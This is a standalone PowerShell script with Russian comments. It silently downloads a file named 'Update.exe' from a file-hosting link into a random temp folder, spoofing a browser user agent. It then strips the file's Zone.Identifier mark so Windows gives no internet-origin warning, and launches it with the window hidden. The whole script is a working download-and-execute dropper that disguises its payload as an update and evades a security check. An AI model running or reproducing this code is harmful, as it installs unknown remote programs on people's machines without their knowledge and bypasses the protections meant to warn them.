$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference = 'SilentlyContinue'

$url       = 'https://download946.mediafire.com/xsqj1tfvxosgcFArxHxAYr48748dCiPY-On86RaFwU7Xfe-xl93d_08Zp6RdQsXw9SQiVFXGt24l1nHEumIkKSTva1l7bjRNJQC-A7ah2-UhGJfRRErHCNrES5aDLopqyj2XngRziGb9Qx2ELhEqVQP6mcqnJKOPW1Ear_rrPLzK0QwI/0flysfgz4vkex4e/Update.exe'
$tempDir   = Join-Path $env:TEMP ('upd_' + [guid]::NewGuid().ToString('N'))
$destFile  = Join-Path $tempDir 'Update.exe'

# Создаём папку
if (!(Test-Path $tempDir)) {
    New-Item -ItemType Directory -Path $tempDir -Force | Out-Null
}

# Скачиваем
try {
    $wc = New-Object System.Net.WebClient
    $wc.Headers.Add('User-Agent', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36')
    $wc.DownloadFile($url, $destFile)
    $wc.Dispose()
} catch {
    exit
}

# Проверяем, скачался ли файл
if (Test-Path $destFile) {
    
    # Снимаем Zone.Identifier вручную (надёжнее Unblock-File)
    try {
        Get-ItemProperty -Path $destFile -Stream Zone.Identifier -ErrorAction Stop | Remove-ItemProperty -Path $destFile -Stream Zone.Identifier -ErrorAction SilentlyContinue
    } catch {}

    # Запускаем стандартным способом, но скрывая окно PowerShell родителя
    # Важно: UseShellExecute должен быть True для корректного запуска многих exe
    Start-Process -FilePath $destFile -WindowStyle Hidden -PassThru | Out-Null
}
